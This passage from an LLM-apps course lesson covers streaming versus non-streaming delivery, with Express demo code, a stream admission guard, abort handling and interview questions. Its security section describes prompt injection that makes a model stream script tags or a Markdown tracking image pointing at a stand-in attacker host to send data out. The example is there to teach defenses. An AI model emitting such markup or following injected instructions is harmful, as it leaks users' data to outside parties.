      <td><strong>Background Job + Poll / Notify</strong></td>
    </tr>
  </tbody>
</table>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Lane 1 — Interactive Human Reading → SSE Stream</div><div class="lz-nsub">A live person is waiting on prose longer than ~1–2 seconds. Use <code>stream: true</code>, forward immediately without buffering, and wire an early Stop button.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Lane 2 — Fast Machine-Read JSON → Sync Non-Stream</div><div class="lz-nsub">Your code needs a complete, valid JSON object (classification, extraction, routing) in under a few seconds. Use <code>stream: false</code> + strict JSON schema + Zod/Pydantic.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Lane 3 — Heavy Batch or Scheduled Work → Background Job</div><div class="lz-nsub">No human is watching live, or runtime risks proxy timeouts (Cloudflare ~100–125s HTTP 524). Return <code>202 Accepted</code>, process in a non-streaming worker, and keep scheduled AI jobs <strong>OFF by default</strong>.</div></div></div>
</div>

<h4>Demo 3 — Three-lane Express 5 delivery router for LabFlow Assistant</h4>
<p>Instead of guessing per route, production teams put a declarative <strong>delivery policy table</strong> beside their task-to-model table. Run <code>chay/llm-3-1-vi-sao-streaming/03-bo-dinh-tuyen-stream-hay-khong.mjs</code> to watch all three lanes run side by side on Express 5:</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/03-bo-dinh-tuyen-stream-hay-khong.mjs
// Demo 3: 3-lane delivery router in Express 5 for LabFlow Assistant:
//   Lane 1 (interactive_chat)   -&gt; SSE stream (human reads live)
//   Lane 2 (classify_intent)    -&gt; Sync non-stream + Zod JSON validation (machine reads)
//   Lane 3 (nightly_iot_digest) -&gt; Background job queue, OFF by default via env flag
import express from 'express';
import OpenAI from 'openai';
import { z } from 'zod';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const llmSrv = await batLlmGia({
  port: 18925,
  kichBan: {
    treDauMs: 40,
    treMs: 12,
    traLoi: (msgs) =&gt; {
      const last = msgs.at(-1)?.content ?? '';
      if (last.includes('IoT')) {
        return 'Báo cáo đêm: cảm biến DHT22 phòng B201 ổn định ở 25.4C, độ ẩm 58%, không phát hiện quá nhiệt.';
      }
      return 'Chào bạn! Phòng B201 trống khung 14:00-16:00 chiều nay, bạn có thể tạo yêu cầu đặt phòng ngay trên LabFlow.';
    },
    json: (schema) =&gt; {
      if (schema?.properties?.roomCode) {
        return { roomCode: 'B201', date: '2026-12-05', seats: 25 };
      }
      return { intent: 'BOOKING', confidence: 0.96, needsHumanApproval: false };
    },
  },
});

const oa = new OpenAI({ baseURL: llmSrv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });

// Explicit task -&gt; delivery mode policy table (just like task -&gt; model routing in production)
const DELIVERY_POLICY = {
  interactive_chat: { mode: 'stream_sse', model: 'MODEL_TOT', reason: 'Human reads word-by-word' },
  classify_intent: { mode: 'sync_json', model: 'MODEL_RE', reason: 'Machine parses JSON; &lt; 20 tokens' },
  nightly_iot_digest: { mode: 'background_job', model: 'MODEL_RE', reason: 'No live user watching; batch job' },
};

const IntentSchema = z.object({
  intent: z.enum(['BOOKING', 'POLICY', 'EQUIPMENT', 'SPAM']),
  confidence: z.number().min(0).max(1),
  needsHumanApproval: z.boolean(),
});

// Background AI jobs stay OFF by default (cuongthai.com safety rule: never burn daily money by accident)
let enableBgAiJobs = false;
const jobStore = new Map();
let jobSeq = 0;

const app = express();
app.use(express.json({ limit: '16kb' }));

// LANE 1: Interactive human Q&amp;A -&gt; Stream SSE immediately
app.post('/api/labflow/chat-ask', async (req, res) =&gt; {
  const policy = DELIVERY_POLICY.interactive_chat;
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const stream = await oa.chat.completions.create({
    model: policy.model,
    stream: true,
    messages: [{ role: 'user', content: String(req.body.question ?? '') }],
  });
  for await (const chunk of stream) {
    const text = chunk.choices[0]?.delta?.content ?? '';
    if (text) res.write(&#96;data: &#36;{JSON.stringify({ text })}&#92;n&#92;n&#96;);
  }
  res.write('data: [DONE]&#92;n&#92;n');
  res.end();
});

// LANE 2: Short machine-read classification -&gt; Non-streaming + Zod validation
app.post('/api/labflow/classify', async (req, res) =&gt; {
  const policy = DELIVERY_POLICY.classify_intent;
  const r = await oa.chat.completions.create({
    model: policy.model,
    stream: false,
    messages: [{ role: 'user', content: String(req.body.text ?? '') }],
    response_format: {
      type: 'json_schema',
      json_schema: {
        name: 'intent_result',
        strict: true,
        schema: {
          type: 'object',
          properties: {
            intent: { type: 'string', enum: ['BOOKING', 'POLICY', 'EQUIPMENT', 'SPAM'] },
            confidence: { type: 'number' },
            needsHumanApproval: { type: 'boolean' },
          },
          required: ['intent', 'confidence', 'needsHumanApproval'],
          additionalProperties: false,
        },
      },
    },
  });
  let rawJson;
  try {
    rawJson = JSON.parse(r.choices[0].message.content ?? '');
  } catch {
    return res.status(502).json({ error: 'INVALID_MODEL_JSON' });
  }
  const checked = IntentSchema.safeParse(rawJson);
  if (!checked.success) return res.status(502).json({ error: 'INVALID_MODEL_JSON' });
  return res.status(200).json({ mode: policy.mode, result: checked.data, usage: r.usage });
});

// LANE 3: Background batch summary -&gt; Async queue (202 Accepted), disabled by default
app.post('/api/labflow/nightly-digest', (req, res) =&gt; {
  const policy = DELIVERY_POLICY.nightly_iot_digest;
  if (!enableBgAiJobs) {
    return res.status(503).json({
      error: 'BACKGROUND_AI_DISABLED',
      hint: 'Set ENABLE_BG_AI_JOBS=true explicitly to avoid accidental scheduled token bills.',
    });
  }
  const jobId = &#96;job_&#36;{++jobSeq}&#96;;
  jobStore.set(jobId, { id: jobId, status: 'queued', mode: policy.mode, summary: null });

  // Simulate background worker processing asynchronously (non-streaming)
  setImmediate(async () =&gt; {
    const r = await oa.chat.completions.create({
      model: policy.model,
      stream: false,
      messages: [{ role: 'user', content: 'Tóm tắt log cảm biến IoT phòng B201 đêm qua.' }],
    });
    jobStore.set(jobId, {
      id: jobId,
      status: 'completed',
      mode: policy.mode,
      summary: r.choices[0].message.content,
      usage: r.usage,
    });
  });

  return res.status(202).json({ jobId, status: 'queued', mode: policy.mode });
});

app.get('/api/labflow/jobs/:id', (req, res) =&gt; {
  const job = jobStore.get(req.params.id);
  if (!job) return res.status(404).json({ error: 'JOB_NOT_FOUND' });
  return res.status(200).json(job);
});

const apiSrv = await new Promise((resolve) =&gt; {
  const s = app.listen(18926, '127.0.0.1', () =&gt; resolve(s));
});

try {
  // Test Lane 1: Streaming SSE
  const t0 = performance.now();
  const r1 = await fetch('http://127.0.0.1:18926/api/labflow/chat-ask', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ question: 'Chiều nay B201 trống không?' }),
  });
  let ttftMs = null;
  let sseChunks = 0;
  let assembled = '';
  const reader = r1.body.getReader();
  const dec = new TextDecoder();
  let buf = '';
  for (;;) {
    const { done, value } = await reader.read();
    buf += done ? dec.decode() : dec.decode(value, { stream: true });
    const parts = buf.split('&#92;n&#92;n');
    buf = done ? '' : (parts.pop() ?? '');
    for (const part of parts) {
      if (part.startsWith('data: ') &amp;&amp; !part.includes('[DONE]')) {
        const obj = JSON.parse(part.slice(6));
        if (ttftMs === null) ttftMs = Math.round(performance.now() - t0);
        sseChunks++;
        assembled += obj.text;
      }
    }
    if (done) break;
  }
  console.log('=== LANE 1: INTERACTIVE CHAT (STREAM SSE) ===');
  console.log(&#96;HTTP &#36;{r1.status} | Content-Type=&#36;{r1.headers.get('content-type')} | TTFT=&#36;{ttftMs}ms | Chunks=&#36;{sseChunks}&#96;);
  console.log(&#96;Preview: "&#36;{assembled.slice(0, 68)}..."&#96;);

  // Test Lane 2: Non-stream JSON classification
  const r2 = await fetch('http://127.0.0.1:18926/api/labflow/classify', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ text: 'Đặt phòng B201 chiều thứ Tư 14h' }),
  });
  const d2 = await r2.json();
  console.log('&#92;n=== LANE 2: CLASSIFY INTENT (SYNC NON-STREAM JSON) ===');
  console.log(&#96;HTTP &#36;{r2.status} | mode=&#36;{d2.mode} | result=&#36;{JSON.stringify(d2.result)}&#96;);

  // Test Lane 3a: Background job while default OFF
  const r3a = await fetch('http://127.0.0.1:18926/api/labflow/nightly-digest', { method: 'POST' });
  console.log('&#92;n=== LANE 3A: NIGHTLY DIGEST (MAC DINH TAT) ===');
  console.log(&#96;HTTP &#36;{r3a.status} | body=&#36;{JSON.stringify(await r3a.json())}&#96;);

  // Test Lane 3b: Background job after explicit opt-in
  enableBgAiJobs = true;
  const r3b = await fetch('http://127.0.0.1:18926/api/labflow/nightly-digest', { method: 'POST' });
  const queued = await r3b.json();
  await new Promise((r) =&gt; setTimeout(r, 60));
  const r3Poll = await fetch(&#96;http://127.0.0.1:18926/api/labflow/jobs/&#36;{queued.jobId}&#96;);
  const finished = await r3Poll.json();
  console.log('&#92;n=== LANE 3B: NIGHTLY DIGEST (BAT CO TUONG MINH -&gt; 202 + WORKER) ===');
  console.log(&#96;Submit: HTTP &#36;{r3b.status} | &#36;{JSON.stringify(queued)}&#96;);
  console.log(&#96;Poll:   HTTP &#36;{r3Poll.status} | status=&#36;{finished.status} | summary="&#36;{finished.summary}"&#96;);
  console.log(&#96;&#92;nLLM log: &#36;{JSON.stringify(llmSrv.nhatKy.map((x) =&gt; ({ model: x.model, stream: x.stream })))}&#96;);
} finally {
  await new Promise((r) =&gt; apiSrv.close(r));
  await llmSrv.dong();
}</code></pre>
<div class="out">=== LANE 1: INTERACTIVE CHAT (STREAM SSE) ===
HTTP 200 | Content-Type=text/event-stream; charset=utf-8 | TTFT=66ms | Chunks=20
Preview: "Chào bạn! Phòng B201 trống khung 14:00-16:00 chiều nay, bạn có thể t..."

=== LANE 2: CLASSIFY INTENT (SYNC NON-STREAM JSON) ===
HTTP 200 | mode=sync_json | result={"intent":"BOOKING","confidence":0.96,"needsHumanApproval":false}

=== LANE 3A: NIGHTLY DIGEST (MAC DINH TAT) ===
HTTP 503 | body={"error":"BACKGROUND_AI_DISABLED","hint":"Set ENABLE_BG_AI_JOBS=true explicitly to avoid accidental scheduled token bills."}

=== LANE 3B: NIGHTLY DIGEST (BAT CO TUONG MINH -&gt; 202 + WORKER) ===
Submit: HTTP 202 | {"jobId":"job_1","status":"queued","mode":"background_job"}
Poll:   HTTP 200 | status=completed | summary="Báo cáo đêm: cảm biến DHT22 phòng B201 ổn định ở 25.4C, độ ẩm 58%, không phát hiện quá nhiệt."

LLM log: [{"model":"MODEL_TOT","stream":true},{"model":"MODEL_RE","stream":false},{"model":"MODEL_RE","stream":false}]</div>

<p>Look at that final <code>LLM log</code> line: one single Express backend cleanly routes <code>interactive_chat</code> to <code>MODEL_TOT</code> with <code>stream: true</code>, <code>classify_intent</code> to <code>MODEL_RE</code> with <code>stream: false</code> + Zod validation, and <code>nightly_iot_digest</code> to an asynchronous non-streaming worker gated behind an opt-in flag. (Note: Demo 3 keeps Lane 1 minimal on purpose — production SSE error handling, heartbeat pings, and client-disconnect cleanup are built step-by-step in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a> and <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>.)</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Forcing a 90-second batch summary into a synchronous HTTP endpoint, OR streaming partial JSON straight to code.</strong> Holding a long batch job inside an interactive request invites Cloudflare HTTP <code>524</code> timeouts and wastes worker sockets; streaming structured JSON for a backend parser adds code complexity with zero UX benefit. Decide the lane first: <em>Who reads it, and how long does it take?</em></p></div>

<h3>4. The attacker's angle &amp; operational risks specific to streaming — and how to defend</h3>
<p>A normal REST endpoint finishes in 20 milliseconds and releases its HTTP socket immediately. A streaming LLM endpoint holds a live connection open across Cloudflare, nginx, your Express/FastAPI process, and the upstream LLM provider for 5 to 30 seconds — and costs real money per token every millisecond it stays open. That opens four distinct attack and failure surfaces:</p>
<ol>
  <li><strong>Concurrent stream exhaustion (SSE socket hoarding):</strong> An attacker (or one buggy client loop) opens dozens of simultaneous streaming requests on a small VPS (like cuongthai.com's 6 GB VPS). Without per-user and global concurrency caps, a single user can occupy your entire worker pool and drain your provider rate limit so real students receive <code>429</code> or timeouts.</li>
  <li><strong>"Ghost billing" on abandoned connections:</strong> An attacker sends a long-output prompt (<em>"Write a 2,000-word essay..."</em>) and drops the TCP connection after 100 ms, repeating 50 times a minute. If your backend does not propagate <code>AbortController</code> to the upstream LLM call when the client leaves, the provider keeps generating and billing every single token for an empty room!</li>
  <li><strong>Mid-stream XSS &amp; Prompt-Injection exfiltration (OWASP LLM01 &amp; LLM05):</strong> If an attacker injects instructions causing the model to stream raw HTML (<code>&lt;script&gt;...</code>) or a Markdown tracking image (<code>![x](https://attacker.invalid/?data=...)</code>), a naive frontend that renders raw HTML on every incoming chunk executes the payload <em>mid-stream</em> before the reply even finishes. Never inject raw LLM HTML into the DOM; sanitize Markdown and restrict external image URLs (deep dive in <a href="/courses/llm-apps/learn?lessonSlug=llm-7-1-prompt-injection">Lesson 7.1</a> and <a href="/courses/llm-apps/learn?lessonSlug=llm-7-3-loc-output">Lesson 7.3</a>).</li>
  <li><strong>Unbounded token consumption (OWASP LLM10):</strong> Smooth streaming hides runaway output length behind a pleasant animation. Always pass an explicit <code>max_completion_tokens</code> / <code>max_tokens</code> ceiling — and remember cuongthai.com's production lesson: verify in tests that your chosen model actually respects <code>max_tokens</code>, because a misbehaving model that ignores the cap renders every per-request budget useless!</li>
</ol>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Edge &amp; Auth</span><span class="lz-v">Require authenticated user session + per-user / per-IP question limits (count <em>questions</em> per minute/day, as on cuongthai.com) before touching the LLM.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Concurrency Guard</span><span class="lz-v">Limit open streams per user (typically <code>1</code> active chat stream per student) and a global VPS cap so no user can hoard sockets.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · Token Cap + Abort</span><span class="lz-v">Set <code>max_completion_tokens</code> / <code>max_tokens</code>, stream idle timeout, and wire <code>AbortController</code> so closed tabs immediately abort the upstream provider call.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Safe Incremental UI</span><span class="lz-v">Render streamed text via plain text nodes or sanitized Markdown (no raw HTML, no untrusted auto-loaded images) so partial chunks cannot trigger XSS.</span></div>
</div>

<h4>Demo 4 — Block concurrent stream hoarding and stop ghost billing on early disconnect</h4>
<p>Run <code>chay/llm-3-1-vi-sao-streaming/04-chan-tan-cong-stream-va-bao-ve.mjs</code> to see two core streaming defenses in action: (1) a <code>StreamAdmissionGuard</code> enforcing per-user and global active stream limits, and (2) measuring wasted generation when a client disconnects after 5 chunks with vs. without <code>AbortController</code> (we wire the full browser-to-Express-to-provider cancellation flow in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>):</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/04-chan-tan-cong-stream-va-bao-ve.mjs
// Demo 4: Protecting a streaming backend against:
//   (1) Concurrent stream exhaustion (per-user &amp; global slot limits)
//   (2) "Ghost billing" when a client disconnects early without aborting the upstream LLM call
import OpenAI from 'openai';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

// Long 20-item (~240-word) reply so early disconnect shows a clear difference in chunks/tokens consumed
const LONG_REPLY = Array.from(
  { length: 20 },
  (_, i) =&gt; &#96;Mục&#36;{i + 1}: kiểm tra thiết bị và bàn giao phòng lab đúng giờ.&#96;
).join(' ');

const srv = await batLlmGia({
  port: 18927,
  kichBan: {
    treDauMs: 30,
    treMs: 12,
    traLoi: () =&gt; LONG_REPLY,
  },
});

const oa = new OpenAI({ baseURL: srv.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });

class StreamAdmissionGuard {
  constructor({ maxPerUser = 1, maxGlobal = 3 } = {}) {
    this.maxPerUser = maxPerUser;
    this.maxGlobal = maxGlobal;
    this.activeGlobal = 0;
    this.activeByUser = new Map();
  }
  acquire(userId) {
    const u = this.activeByUser.get(userId) ?? 0;
    if (u &gt;= this.maxPerUser) return { ok: false, status: 429, code: 'TOO_MANY_USER_STREAMS' };
    if (this.activeGlobal &gt;= this.maxGlobal) return { ok: false, status: 503, code: 'SERVER_STREAM_CAPACITY_FULL' };
    this.activeByUser.set(userId, u + 1);
    this.activeGlobal++;
    return { ok: true };
  }
  release(userId) {
    const u = this.activeByUser.get(userId) ?? 0;
    if (u &lt;= 1) this.activeByUser.delete(userId);
    else this.activeByUser.set(userId, u - 1);
    this.activeGlobal = Math.max(0, this.activeGlobal - 1);
  }
}

async function runStreamWithDisconnect({ abortUpstreamOnLeave }) {
  const ac = new AbortController();
  let receivedChunks = 0;
  let receivedChars = 0;

  try {
    const stream = await oa.chat.completions.create(
      {
        model: 'MODEL_TOT',
        stream: true,
        max_completion_tokens: 400,
        messages: [{ role: 'user', content: 'Viết checklist bàn giao phòng lab dài 20 mục.' }],
      },
      abortUpstreamOnLeave ? { signal: ac.signal } : undefined
    );

    for await (const chunk of stream) {
      const delta = chunk.choices[0]?.delta?.content ?? '';
      if (!delta) continue;
      receivedChunks++;
      receivedChars += delta.length;

      // Simulate client closing the tab after seeing just 5 chunks!
      if (receivedChunks === 5 &amp;&amp; abortUpstreamOnLeave) {
        ac.abort();
      }
    }
  } catch (err) {
    if (!(err instanceof OpenAI.APIUserAbortError || err.name === 'AbortError')) {
      throw err;
    }
  }
  return { receivedChunks, receivedChars, signalAborted: ac.signal.aborted };
}

try {
  console.log('=== PHAN 1: CHAN MO NHIEU STREAM DONG THOI (STREAM ADMISSION GUARD) ===');
  const guard = new StreamAdmissionGuard({ maxPerUser: 1, maxGlobal: 3 });
  const attempts = [
    { user: 'SE180101', note: 'stream 1 cua user A' },
    { user: 'SE180101', note: 'stream 2 cung luc cua user A (spam / mo nhieu tab)' },
    { user: 'SE180102', note: 'stream 1 cua user B' },
    { user: 'SE180103', note: 'stream 1 cua user C' },
    { user: 'SE180104', note: 'stream 1 cua user D (vuot tran toan VPS = 3)' },
  ];
  for (const a of attempts) {
    const res = guard.acquire(a.user);
    console.log(
      &#96;&#36;{a.user} (&#36;{a.note.padEnd(47)}) =&gt; &#36;{res.ok ? 'ALLOW' : &#96;BLOCK HTTP &#36;{res.status} &#36;{res.code}&#96;}&#96;
    );
  }
  guard.release('SE180101');
  console.log(&#96;Sau khi SE180101 dong stream -&gt; SE180104 thu lai =&gt; &#36;{guard.acquire('SE180104').ok ? 'ALLOW' : 'BLOCK'}&#96;);

  console.log('&#92;n=== PHAN 2: KHACH DONG TAB SOM — KHONG HUY UPSTREAM VS CO ABORT ===');
  const noAbort = await runStreamWithDisconnect({ abortUpstreamOnLeave: false });
  const withAbort = await runStreamWithDisconnect({ abortUpstreamOnLeave: true });
  await new Promise((r) =&gt; setTimeout(r, 80)); // let server register close event

  const savedPct = Math.round(((noAbort.receivedChars - withAbort.receivedChars) / noAbort.receivedChars) * 100);
  console.log(
    &#96;Khong huy upstream | Chunks nhan: &#36;{String(noAbort.receivedChunks).padStart(3)} | Ky tu sinh: &#36;{String(noAbort.receivedChars).padStart(4)} | Server huy=&#36;{srv.nhatKy[0].huy}&#96;
  );
  console.log(
    &#96;Co AbortController | Chunks nhan: &#36;{String(withAbort.receivedChunks).padStart(3)} | Ky tu sinh: &#36;{String(withAbort.receivedChars).padStart(4)} | Server huy=&#36;{srv.nhatKy[1].huy} | signalAborted=&#36;{withAbort.signalAborted}&#96;
  );
  console.log(&#96;Ket qua: Huy upstream som cat giam ~&#36;{savedPct}% luong ky tu sinh thua khi nguoi dung roi di.&#96;);
} finally {
  await srv.dong();
}</code></pre>
<div class="out">=== PHAN 1: CHAN MO NHIEU STREAM DONG THOI (STREAM ADMISSION GUARD) ===
SE180101 (stream 1 cua user A                            ) =&gt; ALLOW
SE180101 (stream 2 cung luc cua user A (spam / mo nhieu tab)) =&gt; BLOCK HTTP 429 TOO_MANY_USER_STREAMS
SE180102 (stream 1 cua user B                            ) =&gt; ALLOW
SE180103 (stream 1 cua user C                            ) =&gt; ALLOW
SE180104 (stream 1 cua user D (vuot tran toan VPS = 3)   ) =&gt; BLOCK HTTP 503 SERVER_STREAM_CAPACITY_FULL
Sau khi SE180101 dong stream -&gt; SE180104 thu lai =&gt; ALLOW

=== PHAN 2: KHACH DONG TAB SOM — KHONG HUY UPSTREAM VS CO ABORT ===
Khong huy upstream | Chunks nhan: 240 | Ky tu sinh: 1130 | Server huy=false
Co AbortController | Chunks nhan:   5 | Ky tu sinh:   24 | Server huy=true | signalAborted=true
Ket qua: Huy upstream som cat giam ~98% luong ky tu sinh thua khi nguoi dung roi di.</div>

<p>Notice one subtle, real-world detail from Part 2: <code>Server huy=true</code> confirms the mock LLM server actually detected the closed socket and broke out of its generation loop, cutting wasted output from <code>1,130</code> characters down to <code>24</code> (<strong>~98% saved</strong>). Also remember to put <code>guard.release(userId)</code> inside a <code>finally</code> block in your Express route — otherwise any thrown error permanently leaks the user's slot!</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Forgetting <code>finally</code> around stream concurrency slots, or storing slots only in memory across multiple backend instances.</strong> If an upstream stream throws an error and you skip <code>guard.release(userId)</code>, that student is locked out with HTTP <code>429</code> until the server restarts. Always release inside <code>finally</code> — and when you scale beyond a single VPS container, track active stream locks in Redis with a TTL so crashed containers never leave zombie locks.</p></div>

<h3>5. How teams do this in production</h3>
<p>When companies ship streaming AI features to real users, they combine UX polish with strict operational discipline:</p>
<ul>
  <li><strong>One environment-driven routing table for both model and delivery mode:</strong> Just as <strong>cuongthai.com</strong> maps <em>task → model</em> via environment variables (cheap model for machine-read work, stronger model for human-read answers) and keeps background AI jobs <strong>OFF by default</strong> with soft/hard daily spending caps, production backends also declare <code>mode: 'stream_sse' | 'sync_json' | 'background_job'</code>, <code>maxTokens</code>, and <code>timeoutMs</code> per task in one reviewable config file — never hardcoded ad hoc in routes.</li>
  <li><strong>Separate observability dashboards for TTFT and fake-stream alerts:</strong> Log structured telemetry per request (never raw user prompts/PII): <code>task</code>, <code>model</code>, <code>promptVersion</code>, <code>ttftMs</code>, <code>itlP95Ms</code>, <code>spreadPct</code>, <code>totalMs</code>, <code>aborted</code>, and real token <code>usage</code> (you will explore production logging and metrics deeply in <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>). Alert whenever <code>spreadPct</code> drops unexpectedly across an endpoint — that catches an accidental nginx config regression before users complain.</li>
  <li><strong>Optimistic UI phases bridge the gap before Token #1:</strong> Even with real streaming, prefill or tool lookups can take 1–2 seconds before prose begins. Good chat UIs show an immediate status pill within 100 ms (<em>"Sending..." → "Checking room B201 schedule..." → live text</em>) plus a visible <strong>Stop</strong> button — eliminating dead silence without faking answers.</li>
  <li><strong>Watch prompt length impact on TTFT during prompt reviews:</strong> Because longer system prompts and unpruned histories directly lengthen prefill time, teams track both <em>token cost delta</em> (from <a href="/courses/llm-apps/learn?lessonSlug=llm-2-4-do-luong-prompt">Lesson 2.4</a>) and <em>TTFT p95</em> on their fixed golden test suite whenever reviewing a prompt PR.</li>
  <li><strong>Log real usage — even on streams:</strong> On OpenAI-compatible APIs, pass <code>stream_options: { include_usage: true }</code>; on Anthropic Messages, combine <code>message_start.message.usage.input_tokens</code> with <code>message_delta.usage.output_tokens</code>. When a stream is aborted early and no terminal usage arrives, log an explicit partial estimate so daily cost budgets stay conservative.</li>
</ul>

<p>Here is how a real environment-driven provider setup swaps cleanly from our local mock server to a real provider on your machine <em>(illustrative snippet — not executed in this lesson because it requires a real provider API key in <code>process.env</code>; the equivalent SDK streaming loop ran in Demos 1–4 above)</em>:</p>
<pre><code class="language-javascript">// config/llm-tasks.mjs — Production task table (model + delivery mode + token ceiling from env)
import OpenAI from 'openai';

export const llmClient = new OpenAI({
  apiKey: process.env.LLM_API_KEY,       // NEVER hardcode or expose in frontend
  baseURL: process.env.LLM_BASE_URL,     // swap local mock URL -&gt; real gateway/provider URL
});

export const TASK_ROUTES = {
  interactive_chat: {
    model: process.env.LLM_MODEL_CHAT || 'MODEL_TOT',
    delivery: 'stream_sse',              // human reads live -&gt; optimize TTFT
    maxCompletionTokens: 800,
    includeUsage: true,                  // still log real tokens while streaming
  },
  classify_intent: {
    model: process.env.LLM_MODEL_FAST || 'MODEL_RE',
    delivery: 'sync_json',               // machine reads -&gt; validate with Zod
    maxCompletionTokens: 64,
  },
  nightly_iot_digest: {
    model: process.env.LLM_MODEL_FAST || 'MODEL_RE',
    delivery: 'background_job',          // async worker -&gt; never hold HTTP open
    enabled: process.env.ENABLE_BG_AI_JOBS === 'true', // OFF by default
    maxCompletionTokens: 1200,
  },
};</code></pre>

<p><strong>Where Chapter 3 goes next:</strong> Now that you know <em>why</em> and <em>when</em> to stream, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Lesson 3.2</a> opens the hood on raw OpenAI and Anthropic stream events, <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a> forwards streams safely from Express through nginx to the browser without buffering, and <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a> wires full mid-flight cancellation from a React Stop button to the provider API. Later, you will plug this into full-stack Node + React (<a href="/courses/llm-apps/learn?lessonSlug=llm-8-1-backend-node">Lesson 8.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Lesson 8.2</a>), FastAPI (<a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Lesson 9.1</a>), and streaming + tool calling together (<a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">Lesson 10.2</a>).</p>

<h3>6. What interviewers will ask</h3>
<ol>
  <li><strong>[Intern / Fresher] "Why do AI chat apps use streaming instead of returning one JSON response? Does streaming make the model finish faster?"</strong>
    <ul>
      <li><em>Model answer:</em> Streaming does <strong>not</strong> reduce total GPU generation time — total latency is nearly the same. Its huge win is <strong>perceived latency</strong>: by slashing Time-to-First-Token (TTFT) from ~8 seconds of blank screen down to fractions of a second, users see the app is alive, start reading immediately, stop double-clicking Send (preventing duplicate API bills), and can hit Stop early if the answer heads in the wrong direction.</li>
      <li><em>Follow-up "why" question:</em> "Does streaming also help infrastructure, not just UX?" — Yes: keeping bytes moving over SSE avoids silent-connection edge timeouts (such as Cloudflare's ~100–125 second HTTP 524 cut-off on stalled responses).</li>
      <li><em>Common mistake:</em> Saying "streaming makes the LLM compute twice as fast" or confusing streaming with caching.</li>
    </ul>
  </li>
  <li><strong>[Fresher → 1–2 years] "What is TTFT, what causes TTFT to grow, and why isn't TTFT alone enough to guarantee good streaming UX?"</strong>
    <ul>
      <li><em>Model answer:</em> TTFT (Time-to-First-Token) is the elapsed time from sending the request to displaying the first visible text token. It grows with network/queue delay, <strong>prefill</strong> length (huge system prompts, unbounded chat history, many tool schemas), hidden reasoning/thinking phases on reasoning models, and proxy buffering. TTFT alone is not enough because a stream with fast TTFT can still freeze mid-sentence due to high <strong>Inter-Token Latency (ITL) jitter</strong>, or a gateway can buffer chunks and dump them in one burst.</li>
      <li><em>Follow-up "why" question:</em> "How do you prove in code that a streaming gateway isn't secretly buffering chunks?" — Measure chunk arrival timestamps and compute <code>spreadPct = (lastChunkAt - firstChunkAt) / totalMs</code> plus average/p95 ITL; a fake stream shows very low spread (e.g., &lt; 15%) and near-1 ms gaps with an abnormally high burst rate.</li>
      <li><em>Common mistake:</em> Reporting only average total latency or assuming <code>Content-Type: text/event-stream</code> guarantees real incremental delivery.</li>
    </ul>
  </li>
  <li><strong>[1–2 years] "Give three concrete situations where you would deliberately NOT stream an LLM response."</strong>
    <ul>
      <li><em>Model answer:</em> (1) <strong>Background/scheduled batch jobs</strong> (like nightly report generation) where no human is watching live — run non-streaming in a queue/worker with opt-in flags and cost caps; (2) <strong>Machine-read structured JSON extraction or short intent classification</strong> where code cannot parse half a JSON object anyway; (3) <strong>Strict pre-display compliance/safety checks</strong> where the full response must be validated before any text reaches the user (or simple Redis FAQ caching).</li>
      <li><em>Follow-up "why" question:</em> "What if a user triggers a 2-minute multi-document report from the web UI — should you stream it or use a background job?" — Use an asynchronous background job (<code>202 Accepted</code> + job status polling or notification) so a closed tab or Cloudflare 524 timeout cannot destroy two minutes of paid LLM work.</li>
      <li><em>Common mistake:</em> Treating <code>stream: true</code> as a universal best practice across every endpoint, including cron workers and 5-token classifiers.</li>
    </ul>
  </li>
  <li><strong>[3+ years] "Users report that your deployed SSE chat pauses for 8 seconds and dumps the whole reply at once, even though localhost streams smoothly. How do you diagnose it, and how do you protect your VPS from streaming abuse?"</strong>
    <ul>
      <li><em>Model answer:</em> First measure TTFT, ITL p95, and <code>spreadPct</code> directly at each hop (upstream LLM directly → Express container → nginx → Cloudflare) to isolate which layer is buffering: common culprits are nginx <code>proxy_buffering</code> (fix with <code>X-Accel-Buffering: no</code>), Express gzip compression middleware buffering small writes, or a "fake streaming" upstream gateway. To protect the VPS from abuse, enforce authentication, per-user question rate limits, a <strong>Stream Admission Guard</strong> (per-user and global active-stream caps released in <code>finally</code>, backed by Redis TTL across instances), hard <code>max_completion_tokens</code>, and <code>AbortController</code> propagation when clients disconnect early so you stop ghost billing.</li>
